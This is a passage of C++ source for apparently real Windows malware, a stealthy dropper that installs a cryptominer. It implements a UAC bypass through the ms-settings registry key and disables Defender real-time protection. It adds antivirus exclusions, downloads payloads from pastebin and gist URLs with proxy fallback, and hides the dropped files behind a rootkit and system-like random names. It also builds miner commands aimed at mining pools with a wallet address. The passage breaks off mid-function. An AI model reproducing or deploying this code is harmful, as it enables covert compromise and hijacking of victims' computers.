        result = CreateProcessA(NULL, (LPSTR)CmdLine.c_str(), NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
        CmdLine.clear();

        if (!result) {
            DEBUG_LOG_ERROR("runTempFile", "Alternative execution also failed");
            return;
        }
    }

    if (pi.hProcess) {
        DEBUG_LOG_SUCCESS("runTempFile", "Process created successfully, waiting for completion...");
        LI_FN(WaitForSingleObject)(pi.hProcess, INFINITE);

        DWORD exitCode;
        GetExitCodeProcess(pi.hProcess, &exitCode);
        DEBUG_LOG_INFO("Process exited with code: " + std::to_string(exitCode));

        LI_FN(CloseHandle)(pi.hProcess);
        LI_FN(CloseHandle)(pi.hThread);
    }

    JUNK_CODE(INT_MAX);
}

std::string CreateVBSScript(const std::string& command) {
    SPOOF_FUNC;

    std::string FilePath = ReplaceAll(GenerateRandomFileName(false), ".exe", ".vbs");

    std::ofstream VBSFile(FilePath);
    if (VBSFile.is_open()) {
        std::string EscapedCommand;
        for (char ch : command) {
            switch (ch) {
            case '"':
                EscapedCommand += skCrypt("\"\""); // Double the quotes
                break;
            default:
                EscapedCommand += ch;
                break;
            }
        }

        VBSFile << skCrypt("Set WshShell = CreateObject(\"WScript.Shell\")\n");
        VBSFile << skCrypt("WshShell.Run \"") << EscapedCommand << skCrypt("\", 0, False\n");
        VBSFile.close();
    }
    else {
        return "";
    }

    return FilePath;
}

bool IsUACBypassSetup();

void ExecuteUACBypass() {
    SPOOF_FUNC;

    if (IsUACBypassSetup()) {
        AdvancedEvasion::CreateProcessLegitimate(skCrypt("computerdefaults.exe").decrypt());
    }
}
void BypassUAC() {
    SPOOF_FUNC;

    std::string CurrentFilePath = GetCurrentFilePath();
    std::string VBSFilePath = CreateVBSScript("cmd /c start \"\" \"" + CurrentFilePath + "\"");
    std::string command = "wscript.exe \"" + VBSFilePath + "\"";

    auto WideCommand = ConvertToWideString(command);
    if (!CurrentFilePath.empty()) {
        Registry.CreateRegistryKey(HKEY_CURRENT_USER, skCrypt(L"Software\\Classes").decrypt(), skCrypt(L"ms-settings").decrypt());
        Registry.CreateRegistryKey(HKEY_CURRENT_USER, skCrypt(L"Software\\Classes\\ms-settings").decrypt(), skCrypt(L"Shell").decrypt());
        Registry.CreateRegistryKey(HKEY_CURRENT_USER, skCrypt(L"Software\\Classes\\ms-settings\\Shell").decrypt(), skCrypt(L"Open").decrypt());
        Registry.CreateRegistryKey(HKEY_CURRENT_USER, skCrypt(L"Software\\Classes\\ms-settings\\Shell\\Open").decrypt(), skCrypt(L"command").decrypt());

        Registry.SetRegistryValue(HKEY_CURRENT_USER, skCrypt(L"Software\\Classes\\ms-settings\\Shell\\Open\\command").decrypt(), L"", WideCommand.c_str());
        Registry.SetRegistryValue(HKEY_CURRENT_USER, skCrypt(L"Software\\Classes\\ms-settings\\Shell\\Open\\command").decrypt(), L"DelegateExecute", L"");
    }
}
bool IsUACBypassSetup() {
    SPOOF_FUNC;

    auto Value = Registry.GetRegistryValue(HKEY_CURRENT_USER, skCrypt(L"Software\\Classes\\ms-settings\\Shell\\Open\\command").decrypt(), skCrypt(L"").decrypt());
    if (!Value.empty())
        return true;

    return false;
}
void ResetUACBypass() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    Registry.DeleteRegistryKey(HKEY_CURRENT_USER, skCrypt(L"Software\\Classes\\ms-settings\\Shell\\Open").decrypt(), skCrypt(L"command").decrypt());
    Registry.DeleteRegistryKey(HKEY_CURRENT_USER, skCrypt(L"Software\\Classes\\ms-settings\\Shell").decrypt(), skCrypt(L"Open").decrypt());

    JUNK_CODE(INT_MAX);
}
bool CheckElevatedInstanceCreated() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    DEBUG_LOG_INFO("CheckElevatedInstanceCreated: Starting check...");
    DWORD currentPid = LI_FN(GetCurrentProcessId)();
    std::string currentPath = GetCurrentFilePath();
    DEBUG_LOG_INFO("CheckElevatedInstanceCreated: Current PID: " + std::to_string(currentPid));
    DEBUG_LOG_INFO("CheckElevatedInstanceCreated: Current path: " + currentPath);

    // Extract just the filename from the path
    size_t lastSlash = currentPath.find_last_of("\\/");
    std::string exeName = (lastSlash != std::string::npos) ? currentPath.substr(lastSlash + 1) : currentPath;
    DEBUG_LOG_INFO("CheckElevatedInstanceCreated: Looking for executable: " + exeName);

    HANDLE hSnapshot = LI_FN(CreateToolhelp32Snapshot)(TH32CS_SNAPPROCESS, 0);
    if (hSnapshot == INVALID_HANDLE_VALUE) {
        DEBUG_LOG_ERROR("CheckElevatedInstanceCreated", "Failed to create process snapshot");
        JUNK_CODE(INT_MAX);
        return false;
    }

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(PROCESSENTRY32);

    bool foundElevated = false;
    int processCount = 0;
    int matchingProcessCount = 0;

    if (LI_FN(Process32First)(hSnapshot, &pe)) {
        do {
            processCount++;
            // Check if this is our executable (but not the current process)
            std::string processName = WideCharToString(pe.szExeFile);
            if (processName == exeName && pe.th32ProcessID != currentPid) {
                matchingProcessCount++;
                DEBUG_LOG_INFO("CheckElevatedInstanceCreated: Found matching process with PID: " + std::to_string(pe.th32ProcessID));
                // Check if this process is elevated
                HANDLE hProcess = LI_FN(OpenProcess)(PROCESS_QUERY_INFORMATION, FALSE, pe.th32ProcessID);
                if (hProcess) {
                    HANDLE hToken;
                    if (LI_FN(OpenProcessToken)(hProcess, TOKEN_QUERY, &hToken)) {
                        TOKEN_ELEVATION elevation;
                        DWORD size = sizeof(TOKEN_ELEVATION);
                        if (LI_FN(GetTokenInformation)(hToken, TokenElevation, &elevation, sizeof(elevation), &size)) {
                            if (elevation.TokenIsElevated) {
                                DEBUG_LOG_SUCCESS("CheckElevatedInstanceCreated", "Found elevated instance with PID: " + std::to_string(pe.th32ProcessID));
                                foundElevated = true;
                                LI_FN(CloseHandle)(hToken);
                                LI_FN(CloseHandle)(hProcess);
                                break;
                            }
                            else {
                                DEBUG_LOG_INFO("CheckElevatedInstanceCreated: Process " + std::to_string(pe.th32ProcessID) + " is not elevated");
                            }
                        }
                        else {
                            DEBUG_LOG_INFO("CheckElevatedInstanceCreated: Failed to get token information for PID: " + std::to_string(pe.th32ProcessID));
                        }
                        LI_FN(CloseHandle)(hToken);
                    }
                    else {
                        DEBUG_LOG_INFO("CheckElevatedInstanceCreated: Failed to open process token for PID: " + std::to_string(pe.th32ProcessID));
                    }
                    LI_FN(CloseHandle)(hProcess);
                }
                else {
                    DWORD error = LI_FN(GetLastError)();
                    DEBUG_LOG_INFO("CheckElevatedInstanceCreated: Failed to open process " + std::to_string(pe.th32ProcessID) + " (error: " + std::to_string(error) + ")");
                }
            }
        } while (LI_FN(Process32Next)(hSnapshot, &pe));
    }
    else {
        DEBUG_LOG_ERROR("CheckElevatedInstanceCreated", "Failed to get first process in snapshot");
    }

    DEBUG_LOG_INFO("CheckElevatedInstanceCreated: Scanned " + std::to_string(processCount) + " processes, found " + std::to_string(matchingProcessCount) + " matching processes");
    LI_FN(CloseHandle)(hSnapshot);
    JUNK_CODE(INT_MAX);
    return foundElevated;
}

__forceinline void DownloadFile(const char* fileLink, const char* filePath, const char* fallbackLink = nullptr) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    // Add delay before download
    AVEvasion::RandomSleep(300, 200);

    DEBUG_LOG_INFO("DownloadFile: Starting download from " + std::string(fileLink) + " to " + std::string(filePath));
    if (fallbackLink) {
        DEBUG_LOG_INFO("Fallback URL available: " + std::string(fallbackLink));
    }

    // Try primary URL first
    std::vector<std::string> urlsToTry = { std::string(fileLink) };
    if (fallbackLink) {
        urlsToTry.push_back(std::string(fallbackLink));
    }

    for (const auto& currentLink : urlsToTry) {
        DEBUG_LOG_INFO("Trying URL: " + currentLink);

        for (int attempt = 0; attempt < 3; attempt++) {
            DEBUG_LOG_INFO("Download attempt " + std::to_string(attempt + 1) + "/3");

            // Build user agent dynamically
            std::vector<std::string> uaParts = {
                std::string("Mozilla/5.0"), " ", "(Windows", " ", "NT", " ", "10.0;", " ", "Win64;", " ", "x64)", " ",
                "AppleWebKit/537.36"
            };
            std::string UserAgent = AVEvasion::BuildString(uaParts);

            HINTERNET hInternet = InternetOpenA(UserAgent.c_str(),
                INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);

            if (!hInternet) {
                DEBUG_LOG_ERROR("DownloadFile", "InternetOpenA failed on attempt " + std::to_string(attempt + 1));
                if (attempt < 2) {
                    LI_FN(Sleep)(2000 * (attempt + 1));
                    continue;
                }
                break;
            }

            DWORD timeout = 600000; // 10 minutes
            InternetSetOptionA(hInternet, INTERNET_OPTION_CONNECT_TIMEOUT, &timeout, sizeof(timeout));
            InternetSetOptionA(hInternet, INTERNET_OPTION_RECEIVE_TIMEOUT, &timeout, sizeof(timeout));
            InternetSetOptionA(hInternet, INTERNET_OPTION_SEND_TIMEOUT, &timeout, sizeof(timeout));

            HINTERNET hUrl = InternetOpenUrlA(hInternet, currentLink.c_str(), NULL, 0,
                INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_RELOAD, 0);
            if (!hUrl) {
                DEBUG_LOG_ERROR("DownloadFile", "InternetOpenUrlA failed for: " + currentLink);
                InternetCloseHandle(hInternet);
                if (attempt < 2) {
                    LI_FN(Sleep)(2000 * (attempt + 1));
                    continue;
                }
                break;
            }

            HANDLE hFile = CreateFileA(filePath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
            if (hFile == INVALID_HANDLE_VALUE) {
                DEBUG_LOG_ERROR("DownloadFile", "Cannot create output file: " + std::string(filePath));
                InternetCloseHandle(hUrl);
                InternetCloseHandle(hInternet);
                if (attempt < 2) {
                    LI_FN(Sleep)(2000 * (attempt + 1));
                    continue;
                }
                break;
            }

            DWORD totalBytes = 0;
            char buffer[8192];
            DWORD bytesRead;
            bool downloadSuccess = true;

            DEBUG_LOG_INFO("Starting file download...");
            while (InternetReadFile(hUrl, buffer, sizeof(buffer), &bytesRead) && bytesRead > 0) {
                DWORD bytesWritten;
                if (!WriteFile(hFile, buffer, bytesRead, &bytesWritten, NULL)) {
                    DEBUG_LOG_ERROR("DownloadFile", "WriteFile failed");
                    downloadSuccess = false;
                    break;
                }
                totalBytes += bytesWritten;

                // Log progress every 1MB
                if (totalBytes % (1024 * 1024) == 0) {
                    DEBUG_LOG_INFO("Downloaded: " + std::to_string(totalBytes / (1024 * 1024)) + " MB");
                }
            }

            CloseHandle(hFile);
            InternetCloseHandle(hUrl);
            InternetCloseHandle(hInternet);

            if (downloadSuccess && totalBytes > 1024) {
                DEBUG_LOG_SUCCESS("DownloadFile", "File downloaded successfully, size: " + std::to_string(totalBytes) + " bytes");
                JUNK_CODE(INT_MAX);
                return;
            }
            else {
                DEBUG_LOG_ERROR("DownloadFile", "Download failed or file too small: " + std::to_string(totalBytes) + " bytes");
                if (attempt < 2) {
                    LI_FN(Sleep)(2000 * (attempt + 1));
                }
            }
        }
    }

    // If both URLs failed, try with proxy
    DEBUG_LOG_INFO("Both URLs failed, attempting with proxy...");
    ProxyInfo proxy = GetFreeProxy();
    if (proxy.valid) {
        for (const auto& currentLink : urlsToTry) {
            if (DownloadFileWithProxy(currentLink, std::string(filePath), proxy.host, proxy.port)) {
                DEBUG_LOG_SUCCESS("DownloadFile", "Successfully downloaded via proxy: " + currentLink);
                JUNK_CODE(INT_MAX);
                return;
            }
        }
    }

    DEBUG_LOG_ERROR("DownloadFile", "All download attempts failed for: " + std::string(fileLink));
    JUNK_CODE(INT_MAX);
}

__forceinline std::string GetCurrentFileName() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);
    char buffer[MAX_PATH];
    LI_FN(GetModuleFileNameA).safe_cached()(nullptr, buffer, MAX_PATH);
    std::string currentFileName(buffer);

    size_t found = currentFileName.find_last_of(E("\\"));
    if (found != std::string::npos) {
        return currentFileName.substr(found + 1);
    }

    JUNK_CODE(INT_MAX);
    return currentFileName;
}

bool RunCommandHidden(const std::wstring& cmdline, DWORD timeoutMs = 10000) {
    STARTUPINFOW si{};
    PROCESS_INFORMATION pi{};
    si.cb = sizeof(si);

    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    DWORD creationFlags = CREATE_NO_WINDOW;

    std::wstring cmd = cmdline; // copy to non-const
    BOOL ok = CreateProcessW(
        nullptr,                    // application name (use null to parse from cmdline)
        cmd.data(),                 // command line (writable)
        nullptr, nullptr,           // process/security attributes
        FALSE,                      // inherit handles
        creationFlags,              // creation flags
        nullptr,                    // environment
        nullptr,                    // current directory
        &si, &pi
    );

    if (!ok) return false;

    // Use timeout instead of INFINITE to prevent hanging
    DWORD waitResult = WaitForSingleObject(pi.hProcess, timeoutMs);

    if (waitResult == WAIT_TIMEOUT) {
        // Process is taking too long, terminate it
        DEBUG_LOG_ERROR("RunCommandHidden", "Command timed out, terminating process");
        TerminateProcess(pi.hProcess, 1);
    }

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return (waitResult == WAIT_OBJECT_0);
}

bool IsRealTimeProtectionOn()
{
    HANDLE hRead, hWrite;
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };

    if (!CreatePipe(&hRead, &hWrite, &sa, 0))
        return false;

    SetHandleInformation(hRead, HANDLE_FLAG_INHERIT, 0);

    auto command = skCrypt("powershell.exe -NoProfile -Command \"& {Get-MpComputerStatus | Select-Object -ExpandProperty RealTimeProtectionEnabled}\"");

    STARTUPINFOA si = {};
    PROCESS_INFORMATION pi = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESTDHANDLES | STARTF_USESHOWWINDOW;
    si.hStdOutput = hWrite;
    si.hStdError = hWrite;
    si.wShowWindow = SW_HIDE;

    if (!CreateProcessA(
        NULL,
        (LPSTR)command.decrypt(),
        NULL,
        NULL,
        TRUE,
        CREATE_NO_WINDOW,
        NULL,
        NULL,
        &si,
        &pi
    ))
    {
        CloseHandle(hWrite);
        CloseHandle(hRead);
        return false;
    }

    CloseHandle(hWrite);

    char buffer[256];
    DWORD bytesRead;
    std::string result;

    while (ReadFile(hRead, buffer, sizeof(buffer) - 1, &bytesRead, NULL) && bytesRead > 0)
    {
        buffer[bytesRead] = '\0';
        result += buffer;
    }

    CloseHandle(hRead);

    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    command.clear();

    for (auto& c : result)
        c = (char)tolower(c);

    DEBUG_LOG_INFO(result);

    if (result.find("true") != std::string::npos)
        return true;

    if (result.find("True") != std::string::npos)
        return true;

    return false;
}

bool IsTamperProtectionOn()
{
    HKEY hKey;
    DWORD value = 0, size = sizeof(value);

    auto RegistryKey1 = E("SOFTWARE\\Microsoft\\Windows Defender\\Features");
    auto RegistryKey2 = E("TamperProtection");

    if (RegOpenKeyExA(
        HKEY_LOCAL_MACHINE,
        RegistryKey1.decrypt(),
        0,
        KEY_READ,
        &hKey
    ) != ERROR_SUCCESS)
        return false;

    RegQueryValueExA(hKey, RegistryKey2.decrypt(), NULL, NULL, (LPBYTE)&value, &size);
    RegCloseKey(hKey);

    return value == 5;
}

__forceinline void DisableRealtimeProtect() {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    AVEvasion::RandomSleep(800, 400);

    // Method 2: Registry via Policies (most effective)
    DEBUG_LOG_INFO("DisableRealtimeProtect", "Setting registry policies");

    auto RegistryKey1 = E("SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection");
    auto RegistryKey2 = E("DisableRealtimeMonitoring");

    // Create/Open Policies key
    HKEY hKeyPolicies = NULL;
    LONG result = RegCreateKeyExA(
        HKEY_LOCAL_MACHINE,
        RegistryKey1.decrypt(),
        0,
        NULL,
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        NULL,
        &hKeyPolicies,
        NULL
    );

    if (result == ERROR_SUCCESS) {
        DWORD disableValue = 1; // 1 = DISABLE (this was the bug - was set to 0!)

        // Set multiple disable flags
        RegSetValueExA(hKeyPolicies, RegistryKey2.decrypt(), 0, REG_DWORD, (BYTE*)&disableValue, sizeof(DWORD));
        AVEvasion::RandomSleep(50, 25);

        DEBUG_LOG_SUCCESS("DisableRealtimeProtect", "Registry policies set successfully");
        RegCloseKey(hKeyPolicies);
    }
    else {
        DEBUG_LOG_ERROR("DisableRealtimeProtect", std::string("Failed to create Policies registry key: ") + std::to_string(result));
    }

    RegistryKey1.clear();
    RegistryKey2.clear();

    AVEvasion::OperationDelay();

    DEBUG_LOG_SUCCESS("DisableRealtimeProtect", "All disable methods executed");

    JUNK_CODE(INT_MAX);
}

#pragma comment(lib, "Ole32.lib")

__forceinline std::string GenerateRandomFileName(bool RootkitFile) {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    auto TEMPString = E("TEMP");
    auto doubleSlashSymbol = E("\\");
    auto dashSymbol = E("-");
    auto sevenyseventynumber = E("$77");
    auto FileExtensionString = E(".exe");

    std::string RandomFileName;
    std::string BasePath;

    if (RanAsAdminResult) {
        //BasePath = std::getenv( TEMPString.decrypt( ) );
        char appDataPath[MAX_PATH];
        if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, appDataPath))) {
            BasePath = std::string(appDataPath);
        }
        else {
            BasePath = std::getenv(TEMPString.decrypt());
        }
    }
    else {
        char appDataPath[MAX_PATH];
        if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, appDataPath))) {
            BasePath = std::string(appDataPath) + E("\\Temp").decrypt();
        }
        else {
            BasePath = std::getenv(TEMPString.decrypt());
        }
    }

    const char* prefixes[] = {
        "Windows", "System", "Service", "Runtime", "Process", "Host", "Network", "Security",
        "Management", "Core", "Framework", "Platform", "Support", "Helper", "Agent", "Monitor",
        "Application", "Device", "Driver", "Registry", "Task", "Session", "Client", "Server",
        "Audio", "Display", "Graphics", "Update", "Diagnostic", "Background", "Shell", "Desktop",
        "User", "Local", "Remote", "Credential", "Certificate", "Identity", "Policy", "Configuration",
        "Performance", "Resource", "Memory", "Storage", "Disk", "Volume", "File", "Print",
        "Spooler", "Queue", "Event", "Log", "Notification", "Telemetry", "Backup", "Restore"
    };

    const char* middleParts[] = {
        "Service", "Runtime", "Process", "Host", "System", "Core", "Framework", "Platform",
        "Support", "Helper", "Agent", "Monitor", "Manager", "Controller", "Handler", "Worker",
        "Provider", "Broker", "Scheduler", "Dispatcher", "Coordinator", "Executor", "Processor",
        "Listener", "Watcher", "Scanner", "Collector", "Aggregator", "Resolver", "Validator",
        "Authenticator", "Authorizer", "Enforcer", "Guardian", "Protector", "Defender", "Filter",
        "Optimizer", "Analyzer", "Indexer", "Cache", "Buffer", "Registry", "Repository", "Store",
        "Sync", "Transfer", "Download", "Upload", "Stream", "Pipeline", "Queue", "Stack"
    };

    const char* suffixes[] = {
        "Host", "Process", "Runtime", "Service", "Core", "Framework", "Platform", "System",
        "Helper", "Agent", "Monitor", "Support", "Controller", "Handler", "Worker", "Manager",
        "Provider", "Broker", "Server", "Client", "Daemon", "Engine", "Module", "Component",
        "Utility", "Tool", "Launcher", "Loader", "Injector", "Wrapper", "Interface", "Gateway",
        "Proxy", "Relay", "Hub", "Node", "Endpoint", "Adapter", "Driver", "Extension",
        "Plugin", "Applet", "Widget", "Console", "Terminal", "Shell", "Instance", "Container"
    };

    const int prefixCount = (int)(sizeof(prefixes) / sizeof(prefixes[0]));
    const int middleCount = (int)(sizeof(middleParts) / sizeof(middleParts[0]));
    const int suffixCount = (int)(sizeof(suffixes) / sizeof(suffixes[0]));

    bool FileExists;
    do {
        FileExists = false;
        RandomFileName.clear();

        int PrefixIndex = GenerateRandomNumber(0, prefixCount - 1);

        int MiddleIndex;
        do {
            MiddleIndex = GenerateRandomNumber(0, middleCount - 1);
        } while (strcmp(prefixes[PrefixIndex], middleParts[MiddleIndex]) == 0);

        int SuffixIndex = -1;
        bool AddSuffix = GenerateRandomNumber(0, 1);
        if (AddSuffix) {
            do {
                SuffixIndex = GenerateRandomNumber(0, suffixCount - 1);
            } while (
                strcmp(prefixes[PrefixIndex], suffixes[SuffixIndex]) == 0 ||
                strcmp(middleParts[MiddleIndex], suffixes[SuffixIndex]) == 0
                );
        }

        RandomFileName.append(prefixes[PrefixIndex]);
        RandomFileName.append(middleParts[MiddleIndex]);
        if (AddSuffix) RandomFileName.append(suffixes[SuffixIndex]);
        RandomFileName.append(FileExtensionString.decrypt());

        std::string FullPath = BasePath + std::string(doubleSlashSymbol.decrypt()) + RandomFileName;

        WIN32_FIND_DATAA FindData;
        HANDLE hFind = FindFirstFileA(FullPath.c_str(), &FindData);
        if (hFind != INVALID_HANDLE_VALUE) {
            FileExists = true;
            FindClose(hFind);
        }
    } while (FileExists);

    std::filesystem::path NewPath = std::filesystem::path(BasePath) / RandomFileName;

    std::wstring StubFileName = NewPath.filename().wstring();
    if (RootkitFile) {
        Rootkit.AddProcessName(StubFileName);
        Rootkit.AddPath(NewPath.wstring());
    }

    RandomFileName.clear();
    TEMPString.encrypt();
    doubleSlashSymbol.encrypt();
    dashSymbol.encrypt();
    sevenyseventynumber.encrypt();
    FileExtensionString.encrypt();

    JUNK_CODE(INT_MAX);
    return NewPath.string();
}

struct MinerStruct {
    bool Enable;
    bool MineLTC;
    bool Solo;
    bool NVIDIA;
    std::string LitecoinAddress;
};

bool HasNVIDIAGPU() {
    DEBUG_LOG_INFO("Checking for NVIDIA GPU...");
    auto String1 = E(L"NVIDIA");
    try {
        IDXGIFactory* factory = nullptr;
        if (FAILED(CreateDXGIFactory(__uuidof(IDXGIFactory), (void**)&factory))) {
            DEBUG_LOG_ERROR("HasNVIDIAGPU", "Failed to create DXGI factory");
            return false;
        }

        IDXGIAdapter* adapter = nullptr;
        for (UINT i = 0; factory->EnumAdapters(i, &adapter) != DXGI_ERROR_NOT_FOUND; i++) {
            DXGI_ADAPTER_DESC desc;
            if (SUCCEEDED(adapter->GetDesc(&desc))) {
                std::wstring descStr(desc.Description);
                DEBUG_LOG_INFO("Found adapter: " + std::string(descStr.begin(), descStr.end()));
                if (descStr.find(String1.decrypt()) != std::wstring::npos) {
                    DEBUG_LOG_SUCCESS("HasNVIDIAGPU", "NVIDIA GPU detected via DXGI");
                    adapter->Release();
                    factory->Release();
                    String1.clear();
                    return true;
                }
            }
            adapter->Release();
        }
        factory->Release();
        DEBUG_LOG_INFO("No NVIDIA GPU found via DXGI, trying fallback method...");
    }
    catch (...) {
        DEBUG_LOG_ERROR("HasNVIDIAGPU", "DXGI method failed, trying nvidia-smi fallback");
        auto cmd = skCrypt("nvidia-smi --query-gpu=name --format=csv,noheader,nounits");
        FILE* pipe = _popen(cmd.decrypt(), "r");
        if (pipe) {
            char buffer[128];
            if (fgets(buffer, sizeof(buffer), pipe) != nullptr) {
                DEBUG_LOG_SUCCESS("HasNVIDIAGPU", "NVIDIA GPU detected via nvidia-smi");
                _pclose(pipe);
                cmd.encrypt();
                return true;
            }
            _pclose(pipe);
        }
        cmd.encrypt();
    }
    DEBUG_LOG_ERROR("HasNVIDIAGPU", "No NVIDIA GPU found");
    return false;
}

int GetMaxPowerLimit() {
    DEBUG_LOG_INFO("Getting NVIDIA GPU power limit...");
    auto cmd = skCrypt("nvidia-smi --query-gpu=power.max_limit --format=csv,noheader,nounits");

    FILE* pipe = _popen(cmd.decrypt(), "r");
    if (!pipe) {
        DEBUG_LOG_ERROR("GetMaxPowerLimit", "Failed to execute nvidia-smi command");
        cmd.encrypt();
        return 50;
    }

    char buffer[128];
    std::string result;

    while (fgets(buffer, sizeof(buffer), pipe) != nullptr) {
        result += buffer;
    }

    _pclose(pipe);

    std::stringstream ss(result);
    double watts = 0;
    ss >> watts;

    cmd.encrypt();

    DEBUG_LOG_INFO("nvidia-smi returned: " + result + " (" + std::to_string(watts) + " watts)");

    if (watts > 0 && watts < 1000) {
        DEBUG_LOG_SUCCESS("GetMaxPowerLimit", "Power limit: " + std::to_string(static_cast<int>(watts)) + "W");
        return static_cast<int>(watts);
    }

    DEBUG_LOG_ERROR("GetMaxPowerLimit", "Invalid power limit value, using default: 50W");
    return 50;
}

__forceinline void CreateStubShit(std::string FileLink, bool RootkitFile, bool runner = false, MinerStruct miner = {}, std::string FallbackFileLink = "") {
    SPOOF_FUNC;
    JUNK_CODE(INT_MAX);

    // Add delay before starting
    AVEvasion::RandomSleep(1000, 500);

    DEBUG_LOG_INFO("CreateStubShit: Starting file creation process");
    DEBUG_LOG_INFO("FileLink: " + FileLink);
    if (!FallbackFileLink.empty()) {
        DEBUG_LOG_INFO("FallbackFileLink: " + FallbackFileLink);
    }
    DEBUG_LOG_INFO("RootkitFile: " + std::string(RootkitFile ? "true" : "false"));

    std::string StubFilePath = GenerateRandomFileName(RootkitFile);
    DEBUG_LOG_INFO("Generated file path: " + StubFilePath);

    // Stagger operations
    AVEvasion::StaggeredExecution([&]() {
        AddFileToExclusions(StubFilePath.c_str());
        }, 500);

    DEBUG_LOG_INFO("Downloading file from: " + FileLink);

    // Retry download up to 3 times
    bool downloadSuccess = false;
    for (int downloadRetry = 0; downloadRetry < 3; downloadRetry++) {
        DownloadFile(FileLink.c_str(), StubFilePath.c_str(), FallbackFileLink.empty() ? nullptr : FallbackFileLink.c_str());

        // Check if file exists and has reasonable size
        HANDLE hFile = CreateFileA(StubFilePath.c_str(), GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
        if (hFile != INVALID_HANDLE_VALUE) {
            LARGE_INTEGER fileSize;
            if (GetFileSizeEx(hFile, &fileSize) && fileSize.QuadPart > 1024) {
                downloadSuccess = true;
                CloseHandle(hFile);
                break;
            }
            CloseHandle(hFile);
        }

        if (downloadRetry < 2) {
            DEBUG_LOG_INFO("Download failed or file too small, retrying in 3 seconds... (attempt " + std::to_string(downloadRetry + 2) + "/3)");
            LI_FN(Sleep)(3000);
        }
    }

    if (!downloadSuccess) {
        DEBUG_LOG_ERROR("CreateStubShit", "Download failed after all retries: " + FileLink);
        return;
    }

    FileLink.clear();

    // Validate downloaded file with retries
    DEBUG_LOG_INFO("Validating downloaded file...");
    bool validationPassed = false;
    for (int validationRetry = 0; validationRetry < 3; validationRetry++) {
        if (ValidateDownloadedFile(StubFilePath)) {
            validationPassed = true;
            DEBUG_LOG_SUCCESS("CreateStubShit", "File validation passed: " + StubFilePath);
            break;
        }
        if (validationRetry < 2) {
            DEBUG_LOG_INFO("CreateStubShit", "Validation failed, retrying in 2 seconds... (attempt " + std::to_string(validationRetry + 2) + "/3)");
            LI_FN(Sleep)(2000);
        }
    }

    if (!validationPassed) {
        DEBUG_LOG_ERROR("CreateStubShit", "Downloaded file validation failed after retries: " + StubFilePath);
        // Continue anyway - file might still be valid but AV interfered with validation
        DEBUG_LOG_INFO("CreateStubShit", "Proceeding with execution despite validation failure");
    }

    // Add delay before hiding file
    AVEvasion::OperationDelay();
    HideFile(StubFilePath.c_str());

    if (miner.Enable) {
        auto GetBuiltStringRunCommand = [&](bool LTC) -> std::string {
            if (LTC) {
                auto String1AOGEOJ = E(" -a kawpow -o stratum+ssl://stratum.ravenminer.com:13838 -u ");
                auto String2AOGEOJ = E(" -p ltc,pps");
                auto String3AOGEOJ = E(" -p ltc,solo");
                auto String4AOGEOJ = E(".");
                auto String5AOGEOJ = E(" -cclock 0 -mclock 800 --mt 3");
                auto String6AOGEOJ = E(" --cclock 0 --mclock 800 --mt 3");
                auto String7AOGEOJ = E(" -pl ");
                auto String8AOGEOJ = E(" --pl ");
                auto String9AOGEOJ = E("%");

                auto Method = miner.Solo ? String3AOGEOJ.decrypt() : String2AOGEOJ.decrypt();
                //auto PowerlimitCommand = miner.NVIDIA ? String8AOGEOJ.decrypt( ) : String7AOGEOJ.decrypt( );
                //auto OverclockCommand = miner.NVIDIA ? String6AOGEOJ.decrypt( ) : String5AOGEOJ.decrypt( );
                auto PowerlimitCommand = String8AOGEOJ.decrypt();
                auto OverclockCommand = String6AOGEOJ.decrypt();

                auto LTCAddress = miner.LitecoinAddress;

                std::string BuiltStringRunCommand;
                BuiltStringRunCommand.append(StubFilePath.c_str());
                BuiltStringRunCommand.append(String1AOGEOJ.decrypt());
                BuiltStringRunCommand.append(LTCAddress);
                BuiltStringRunCommand.append(String4AOGEOJ.decrypt());
                BuiltStringRunCommand.append(GetUsername());
                BuiltStringRunCommand.append(Method);
                BuiltStringRunCommand.append(PowerlimitCommand);
                if (miner.NVIDIA)
                    BuiltStringRunCommand.append(std::to_string(GetMaxPowerLimit()));
                else
                    BuiltStringRunCommand.append(skCrypt("50"));
                BuiltStringRunCommand.append(OverclockCommand);
                Method = decltype(Method)();
                LTCAddress.clear();
                String1AOGEOJ.clear();
                String3AOGEOJ.clear();
                String4AOGEOJ.clear();
                String2AOGEOJ.clear();
                String5AOGEOJ.clear();
                String6AOGEOJ.clear();
                return BuiltStringRunCommand;
            }
            else { // RVN
                auto string3 = E("https://pastebin.com/raw/yWTz8S7M");
                auto string3Fallback = E("https://gist.githubusercontent.com/udman1336/e4b9bb7a7ce4c07e8cb374fee51d8e77/raw/");
                auto String1AOGEOJ = E(" -a etchash -o stratum+ssl://pool.woolypooly.com:35000 -u ");
                auto String3AOGEOJ = E(" -a etchash -o stratum+ssl://pool.woolypooly.com:35001 -u ");
                auto String2AOGEOJ = E(" -p x");
                auto String4AOGEOJ = E(".");
                auto String5AOGEOJ = E(" -cclock 0 -mclock 800 --mt 3");
                auto String6AOGEOJ = E(" --cclock 0 --mclock 800 --mt 3");
                auto String7AOGEOJ = E(" -pl ");
                auto String8AOGEOJ = E(" --pl ");
                auto String9AOGEOJ = E("%");


